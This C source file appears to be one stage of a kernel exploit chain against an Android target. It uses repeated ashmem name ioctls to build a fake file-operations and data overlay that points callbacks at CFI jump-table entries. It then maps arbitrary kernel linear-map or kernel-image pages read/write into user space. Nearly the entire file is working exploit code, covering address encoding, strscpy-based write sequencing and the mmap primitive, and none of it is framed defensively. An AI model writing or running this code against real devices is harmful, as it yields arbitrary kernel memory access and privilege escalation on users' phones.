/*
 * Exact .305 kbasep_vinstr_hwcnt_reader_mmap layout model.
 *
 * This module deliberately does not install file->private_data/file->f_op and
 * does not claim a safe teardown.  It only constructs and validates the
 * D/F overlay requested by an external, separately audited collateral-write
 * stage, and exposes a fixed one-page mmap operation.  file->private_data
 * remains the real area; this module never asks for the old fake-D write.
 */
#define _GNU_SOURCE
#include "kbase_mmap_bridge.h"

#include "target.h"

#include <errno.h>
#include <linux/ioctl.h>
#include <stdint.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <unistd.h>

#define KBASE_PAGE_OFFSET             TAS305_LINEAR_START
#define KBASE_LINEAR_SIZE             (TAS305_LINEAR_END - TAS305_LINEAR_START)
#define KBASE_CFI_MMAP_OFF            0x02422ac4ULL
#define KBASE_NAME_AREA_OFF           0x0bU
#define KBASE_FOPS_AREA_OFF           0x40U
#define KBASE_DATA_BASE_OFF           0x60U
#define KBASE_DATA_ORDER_OFF          0x68U
#define KBASE_FOPS_IOCTL_OFF          0x50U
#define KBASE_FOPS_COMPAT_IOCTL_OFF   0x58U
#define KBASE_FOPS_MMAP_OFF           0x60U
#define KBASE_PAGE_ORDER              12U
#define KBASE_MAX_PGOFF               4096U
#define KBASE_REQUIRED_PGOFF_LIMIT    4096U
#define KBASE_MMAP_PROT               (PROT_READ | PROT_WRITE)
#define KBASE_MMAP_FLAGS              MAP_SHARED
#define KBASE_PROGRAM_LENGTH          0xe5U
#define KBASE_CALLBACK_PREFIX_START   0x80U
#define KBASE_IOCTL_SOURCE_OFF        0x85U
#define KBASE_COMPAT_SOURCE_OFF       0x8dU
#define KBASE_CALLBACK_SOURCE_OFF     0x95U
#define KBASE_BASE_PREFIX_START       0x50U
#define KBASE_BASE_SOURCE_OFF         0x55U
#define KBASE_ORDER_SOURCE_OFF        0x5dU

#define ASHMEM_SET_NAME_KBASE \
    _IOW(TAS305_ASHMEM_IOC_TYPE, 1, char[KBASE_MMAP_NAME_BYTES])

_Static_assert(sizeof(off_t) >= 8, "64-bit mmap offset required");
_Static_assert(KBASE_FOPS_AREA_OFF - KBASE_NAME_AREA_OFF == 0x35U,
               "D/F overlay displacement mismatch");
_Static_assert(KBASE_CALLBACK_SOURCE_OFF ==
                   KBASE_FOPS_AREA_OFF - KBASE_NAME_AREA_OFF +
                       KBASE_FOPS_MMAP_OFF,
               "mmap callback source offset mismatch");
_Static_assert(KBASE_IOCTL_SOURCE_OFF ==
                   KBASE_FOPS_AREA_OFF - KBASE_NAME_AREA_OFF +
                       KBASE_FOPS_IOCTL_OFF,
               "ioctl callback source offset mismatch");
_Static_assert(KBASE_COMPAT_SOURCE_OFF ==
                   KBASE_FOPS_AREA_OFF - KBASE_NAME_AREA_OFF +
                       KBASE_FOPS_COMPAT_IOCTL_OFF,
               "compat_ioctl callback source offset mismatch");
_Static_assert(KBASE_BASE_SOURCE_OFF + KBASE_NAME_AREA_OFF ==
                   KBASE_DATA_BASE_OFF,
               "page_addr source offset mismatch");
_Static_assert(KBASE_ORDER_SOURCE_OFF + KBASE_NAME_AREA_OFF ==
                   KBASE_DATA_ORDER_OFF,
               "page_order source offset mismatch");
_Static_assert(KBASE_PROGRAM_LENGTH ==
                   KBASE_FOPS_AREA_OFF - KBASE_NAME_AREA_OFF + 0xa8U + 8U,
               "blob must zero get_unmapped_area through its final byte");
_Static_assert(KBASE_MAX_PGOFF == (1U << KBASE_PAGE_ORDER),
               "page-order geometry mismatch");
_Static_assert(ASHMEM_SET_NAME_KBASE == 0x41007701UL,
               "unexpected ashmem ioctl encoding");

static void put32(unsigned char *bytes, size_t at, uint32_t value) {
    memcpy(bytes + at, &value, sizeof(value));
}

static void put64(unsigned char *bytes, size_t at, uint64_t value) {
    memcpy(bytes + at, &value, sizeof(value));
}

static int value_has_zero_byte(uint64_t value) {
    for (unsigned i = 0; i < 8; i++)
        if (((value >> (i * 8U)) & 0xffU) == 0) return 1;
    return 0;
}

static int direct_page(uint64_t value) {
    if ((value & (KBASE_MMAP_PAGE_SIZE - 1U)) != 0 ||
        value < KBASE_PAGE_OFFSET)
        return 0;
    return value - KBASE_PAGE_OFFSET < KBASE_LINEAR_SIZE;
}

static int direct_object(uint64_t value, size_t length) {
    if (!length || value < KBASE_PAGE_OFFSET ||
        value > UINT64_MAX - (length - 1U))
        return 0;
    return value - KBASE_PAGE_OFFSET < KBASE_LINEAR_SIZE &&
           value + length - 1U - KBASE_PAGE_OFFSET < KBASE_LINEAR_SIZE;
}

static int exact_text_base(uint64_t value) {
    return tas305_kernel_ptr(value) && (value & 0xfffULL) == 0 &&
           (value & 0x1fffffULL) == 0x80000ULL;
}

static int kimage_page(uint64_t text_base, uint64_t value) {
    return exact_text_base(text_base) &&
           !(value & (KBASE_MMAP_PAGE_SIZE - 1U)) && value >= text_base &&
           value < text_base + TAS305_KIMAGE_END_OFF;
}

int kbase_mmap_bridge_classify_page(uint64_t text_base, uint64_t page) {
    if (direct_page(page)) return KBASE_MMAP_ADDRESS_LINEAR;
    if (kimage_page(text_base, page)) return KBASE_MMAP_ADDRESS_KIMAGE;
    return KBASE_MMAP_ADDRESS_INVALID;
}

int kbase_mmap_bridge_address_supported(uint64_t text_base,
                                         uint64_t address, size_t length,
                                         int write_access) {
    if (!length || address > UINT64_MAX - (length - 1U) ||
        !exact_text_base(text_base))
        return 0;
    uint64_t last = address + length - 1U;
    if (address >= TAS305_LINEAR_START && last < TAS305_LINEAR_END)
        return KBASE_MMAP_ADDRESS_LINEAR;
    if (address >= text_base && last < text_base + TAS305_KIMAGE_END_OFF) {
        if (write_access && address < text_base + TAS305_KIMAGE_DATA_OFF)
            return 0;
        return KBASE_MMAP_ADDRESS_KIMAGE;
    }
    return 0;
}

static int find_encoding(uint64_t text_base, uint64_t target_page,
                          uint64_t *base, uint32_t *pgoff) {
    int target_class = kbase_mmap_bridge_classify_page(text_base,
                                                       target_page);
    if (!base || !pgoff || target_class == KBASE_MMAP_ADDRESS_INVALID)
        return -1;
    for (uint32_t n = 0; n < KBASE_REQUIRED_PGOFF_LIMIT; n++) {
        uint64_t decrement = (uint64_t)n * KBASE_MMAP_PAGE_SIZE;
        if (target_page < decrement) break;
        uint64_t candidate = (target_page - decrement) | 0x111ULL;
        uint64_t candidate_page = candidate &
                                  ~(uint64_t)(KBASE_MMAP_PAGE_SIZE - 1U);
        if (!tas305_kernel_ptr(candidate) || value_has_zero_byte(candidate) ||
            kbase_mmap_bridge_classify_page(text_base, candidate_page) !=
                target_class)
            continue;
        if (candidate > UINT64_MAX - decrement ||
            ((candidate + decrement) >> 12) != (target_page >> 12))
            continue;
        *base = candidate;
        *pgoff = n;
        return 0;
    }
    return -1;
}

/* Exact optimized strscpy effect relevant to this target: it commits one
 * eight-byte destination word at a time.  In the word containing the first
 * NUL, the NUL and all later bytes of that word are zeroed, then copying
 * stops without touching later words. */
static int simulate_strscpy8(unsigned char dst[KBASE_MMAP_NAME_BYTES],
                             const unsigned char src[KBASE_MMAP_NAME_BYTES]) {
    for (size_t chunk = 0; chunk < KBASE_MMAP_NAME_BYTES; chunk += 8U) {
        for (size_t i = 0; i < 8U; i++) {
            size_t at = chunk + i;
            if (src[at] != 0) {
                dst[at] = src[at];
                continue;
            }
            memset(dst + at, 0, 8U - i);
            return 0;
        }
    }
    return -1;
}

static int target_chunk_encodable(const unsigned char *target,
                                   size_t length) {
    if (!target || !length || length >= KBASE_MMAP_NAME_BYTES) return 0;
    size_t chunks = (length + 7U) / 8U;
    for (size_t chunk = 0; chunk < chunks; chunk++) {
        size_t start = chunk * 8U;
        size_t end = start + 8U;
        if (end > length) end = length;
        int zero_seen = 0;
        for (size_t i = start; i < end; i++) {
            if (target[i] == 0)
                zero_seen = 1;
            else if (zero_seen)
                return 0;
        }
    }
    return 1;
}

static int build_name_program(const unsigned char *target, size_t length,
                              struct kbase_mmap_name_program *program) {
    if (!program || !target_chunk_encodable(target, length)) return -1;
    memset(program, 0, sizeof(*program));
    memcpy(program->target, target, length);
    program->target_length = length;

    struct kbase_mmap_name_phase *phase = &program->phase[0];
    memset(phase->input, 1, sizeof(phase->input));
    for (size_t i = 0; i < length; i++)
        phase->input[i] = target[i] ? target[i] : 1U;
    phase->input[length] = 0;
    phase->terminator = length;
    program->phase_count = 1;

    size_t chunks = (length + 7U) / 8U;
    for (size_t chunk = chunks; chunk > 0; chunk--) {
        size_t start = (chunk - 1U) * 8U;
        size_t end = start + 8U;
        if (end > length) end = length;
        size_t first_zero = SIZE_MAX;
        for (size_t i = start; i < end; i++) {
            if (target[i] == 0) {
                first_zero = i;
                break;
            }
        }
        if (first_zero == SIZE_MAX) continue;
        if (program->phase_count >= KBASE_MMAP_MAX_NAME_PHASES) return -1;
        phase = &program->phase[program->phase_count++];
        memset(phase->input, 1, sizeof(phase->input));
        for (size_t i = 0; i < first_zero; i++)
            phase->input[i] = target[i] ? target[i] : 1U;
        phase->input[first_zero] = 0;
        phase->terminator = first_zero;
    }
    return 0;
}

static int verify_name_program(const struct kbase_mmap_name_program *program) {
    if (!program || !program->phase_count ||
        program->phase_count > KBASE_MMAP_MAX_NAME_PHASES ||
        !target_chunk_encodable(program->target,
                                program->target_length))
        return -1;
    for (unsigned pattern = 0; pattern < 2; pattern++) {
        unsigned char destination[KBASE_MMAP_NAME_BYTES];
        memset(destination, pattern ? 0xa5 : 0x5a, sizeof(destination));
        for (unsigned i = 0; i < program->phase_count; i++) {
            const struct kbase_mmap_name_phase *phase = &program->phase[i];
            if (phase->terminator >= KBASE_MMAP_NAME_BYTES ||
                phase->input[phase->terminator] != 0 ||
                simulate_strscpy8(destination, phase->input))
                return -1;
        }
        if (memcmp(destination, program->target,
                   program->target_length) != 0 ||
            destination[program->target_length] != 0)
            return -1;
    }
    return 0;
}

static int build_internal(uint64_t area, uint64_t text_base,
                          uint64_t target_page,
                          struct kbase_mmap_plan *out) {
    if (!out || !exact_text_base(text_base) ||
        kbase_mmap_bridge_classify_page(text_base, target_page) ==
            KBASE_MMAP_ADDRESS_INVALID ||
        !direct_object(area, KBASE_NAME_AREA_OFF + KBASE_PROGRAM_LENGTH) ||
        (area & 7U) ||
        text_base > UINT64_MAX - OFF_COMPAT_ASHMEM_IOCTL_CFI)
        return -1;

    memset(out, 0, sizeof(*out));
    out->area = area;
    out->data_ptr = area;
    out->name_ptr = area + KBASE_NAME_AREA_OFF;
    out->fops_ptr = area + KBASE_FOPS_AREA_OFF;
    out->mmap_slot = out->fops_ptr + KBASE_FOPS_MMAP_OFF;
    out->text_base = text_base;
    out->ioctl_cfi = text_base + OFF_ASHMEM_IOCTL_CFI;
    out->compat_ioctl_cfi = text_base + OFF_COMPAT_ASHMEM_IOCTL_CFI;
    out->mmap_cfi = text_base + KBASE_CFI_MMAP_OFF;
    out->target_page = target_page;
    if (!tas305_kernel_ptr(out->data_ptr) ||
        !tas305_kernel_ptr(out->name_ptr) ||
        !tas305_kernel_ptr(out->fops_ptr) || (out->fops_ptr & 7U) ||
        !tas305_kernel_ptr(out->mmap_slot) ||
        !tas305_kernel_ptr(out->ioctl_cfi) ||
        !tas305_kernel_ptr(out->compat_ioctl_cfi) ||
        !tas305_kernel_ptr(out->mmap_cfi) ||
        value_has_zero_byte(out->ioctl_cfi) ||
        value_has_zero_byte(out->compat_ioctl_cfi) ||
        value_has_zero_byte(out->mmap_cfi) ||
        find_encoding(text_base, target_page, &out->encoded_base,
                      &out->pgoff))
        return -1;

    unsigned char target[KBASE_MMAP_NAME_BYTES];
    memset(target, 0, sizeof(target));
    /* page_addr starts five bytes into its source word.  The following word
     * contains its final five bytes, page_order=12, then a zero suffix. */
    memset(target + KBASE_BASE_PREFIX_START, 1,
           KBASE_BASE_SOURCE_OFF - KBASE_BASE_PREFIX_START);
    /* ioctl begins five bytes into its source word.  Three exact CFI jump
     * table entries then occupy one contiguous 24-byte run.  compat_ioctl is
     * kept valid (rather than zero) because a zero compat qword followed by
     * the mmap pointer is not encodable in the same D-relative word. */
    memset(target + KBASE_CALLBACK_PREFIX_START, 1,
           KBASE_IOCTL_SOURCE_OFF - KBASE_CALLBACK_PREFIX_START);
    put64(target, KBASE_IOCTL_SOURCE_OFF, out->ioctl_cfi);
    put64(target, KBASE_COMPAT_SOURCE_OFF, out->compat_ioctl_cfi);
    put64(target, KBASE_BASE_SOURCE_OFF, out->encoded_base);
    put32(target, KBASE_ORDER_SOURCE_OFF, KBASE_PAGE_ORDER);
    put64(target, KBASE_CALLBACK_SOURCE_OFF, out->mmap_cfi);
    if (build_name_program(target, KBASE_PROGRAM_LENGTH, &out->names) ||
        verify_name_program(&out->names))
        return -1;
    return 0;
}

int kbase_mmap_bridge_build(uint64_t area, uint64_t text_base,
                            uint64_t target_page,
                            struct kbase_mmap_plan *out) {
    return build_internal(area, text_base, target_page, out);
}

int kbase_mmap_bridge_validate(const struct kbase_mmap_plan *plan) {
    if (!plan) return -1;
    struct kbase_mmap_plan rebuilt;
    if (build_internal(plan->area, plan->text_base, plan->target_page,
                       &rebuilt))
        return -1;
    return memcmp(&rebuilt, plan, sizeof(rebuilt)) == 0 ? 0 : -1;
}

int kbase_mmap_bridge_apply_name(int fd,
                                 const struct kbase_mmap_plan *plan) {
    if (fd < 0 || kbase_mmap_bridge_validate(plan)) {
        errno = EINVAL;
        return -1;
    }
    if (verify_name_program(&plan->names)) {
        errno = EINVAL;
        return -1;
    }
    for (unsigned i = 0; i < plan->names.phase_count; i++) {
        if (ioctl(fd, ASHMEM_SET_NAME_KBASE,
                  plan->names.phase[i].input) != 0)
            return -1;
    }
    return 0;
}

void *kbase_mmap_bridge_map_page(int fd,
                                 const struct kbase_mmap_plan *plan) {
    return kbase_mmap_bridge_map_page_prot(fd, plan,
                                           PROT_READ | PROT_WRITE);
}

void *kbase_mmap_bridge_map_page_prot(int fd,
                                      const struct kbase_mmap_plan *plan,
                                      int prot) {
    if (fd < 0 || kbase_mmap_bridge_validate(plan) ||
        plan->pgoff >= KBASE_REQUIRED_PGOFF_LIMIT ||
        (prot != PROT_READ && prot != (PROT_READ | PROT_WRITE))) {
        errno = EINVAL;
        return MAP_FAILED;
    }
    uint64_t offset64 = (uint64_t)plan->pgoff * KBASE_MMAP_PAGE_SIZE;
    if (plan->encoded_base > UINT64_MAX - offset64 ||
        ((plan->encoded_base + offset64) >> 12) !=
            (plan->target_page >> 12)) {
        errno = EINVAL;
        return MAP_FAILED;
    }
    off_t offset = (off_t)offset64;
    void *mapping = mmap(NULL, KBASE_MMAP_PAGE_SIZE, prot,
                         KBASE_MMAP_FLAGS, fd, offset);
    if (mapping == MAP_FAILED) return MAP_FAILED;
    if (((uintptr_t)mapping & (KBASE_MMAP_PAGE_SIZE - 1U)) != 0) {
        (void)munmap(mapping, KBASE_MMAP_PAGE_SIZE);
        errno = EFAULT;
        return MAP_FAILED;
    }
    return mapping;
}

int kbase_mmap_bridge_unmap_page(void *mapping) {
    if (!mapping || mapping == MAP_FAILED ||
        ((uintptr_t)mapping & (KBASE_MMAP_PAGE_SIZE - 1U)) != 0) {
        errno = EINVAL;
        return -1;
    }
    return munmap(mapping, KBASE_MMAP_PAGE_SIZE);
}

static uint64_t selftest_next(uint64_t *state) {
    uint64_t value = *state;
    value ^= value << 13;
    value ^= value >> 7;
    value ^= value << 17;
    *state = value;
    return value;
}

int kbase_mmap_bridge_model_selftest(void) {
    const uint64_t model_text = 0xffffffc010080000ULL;
    const uint64_t model_area = 0xffffff8012345000ULL;
    uint64_t state = 0x4b42415345333035ULL;
    unsigned accepted = 0;
    for (unsigned attempts = 0; attempts < 250000U && accepted < 10000U;
         attempts++) {
        uint64_t page_index = selftest_next(&state) &
                              ((KBASE_LINEAR_SIZE >> 12) - 1U);
        if (page_index < KBASE_MAX_PGOFF) page_index += KBASE_MAX_PGOFF;
        uint64_t target = KBASE_PAGE_OFFSET +
                          page_index * KBASE_MMAP_PAGE_SIZE;
        if (!value_has_zero_byte(target)) continue;
        struct kbase_mmap_plan plan;
        if (kbase_mmap_bridge_build(model_area, model_text, target, &plan))
            continue;
        uint64_t offset = (uint64_t)plan.pgoff * KBASE_MMAP_PAGE_SIZE;
        if (plan.pgoff >= KBASE_REQUIRED_PGOFF_LIMIT ||
            value_has_zero_byte(plan.encoded_base) ||
            plan.encoded_base > UINT64_MAX - offset ||
            ((plan.encoded_base + offset) >> 12) != (target >> 12) ||
            kbase_mmap_bridge_validate(&plan) ||
            verify_name_program(&plan.names))
            return -1;
        accepted++;
    }
    if (accepted != 10000U) return -1;

    /* The exact gadget has a separate kimage __pa() branch.  Exercise both
     * readable text/rodata and writable data/bss plans without performing an
     * mmap on the host. */
    const uint64_t kimage_pages[] = {
        model_text,
        model_text + TAS305_KIMAGE_DATA_OFF,
        model_text + TAS305_KIMAGE_END_OFF - KBASE_MMAP_PAGE_SIZE
    };
    for (unsigned i = 0; i < sizeof(kimage_pages) / sizeof(kimage_pages[0]);
         i++) {
        struct kbase_mmap_plan plan;
        if (kbase_mmap_bridge_build(model_area, model_text, kimage_pages[i],
                                    &plan) ||
            kbase_mmap_bridge_validate(&plan) ||
            kbase_mmap_bridge_classify_page(model_text, kimage_pages[i]) !=
                KBASE_MMAP_ADDRESS_KIMAGE)
            return -1;
    }
    if (!kbase_mmap_bridge_address_supported(model_text, model_text, 8, 0) ||
        kbase_mmap_bridge_address_supported(model_text, model_text, 8, 1) ||
        !kbase_mmap_bridge_address_supported(
            model_text, model_text + TAS305_KIMAGE_DATA_OFF, 8, 1) ||
        kbase_mmap_bridge_address_supported(
            model_text, model_text + TAS305_KIMAGE_END_OFF, 8, 0))
        return -1;

    struct kbase_mmap_plan negative;
    if (kbase_mmap_bridge_build(model_area, model_text,
                                KBASE_PAGE_OFFSET + 1U, &negative) == 0 ||
        kbase_mmap_bridge_build(model_area + 1U, model_text,
                                KBASE_PAGE_OFFSET + 0x2000000ULL,
                                &negative) == 0 ||
        kbase_mmap_bridge_build(model_area, model_text + 0x1000ULL,
                                KBASE_PAGE_OFFSET + 0x2000000ULL,
                                &negative) == 0)
        return -1;
    return 0;
}
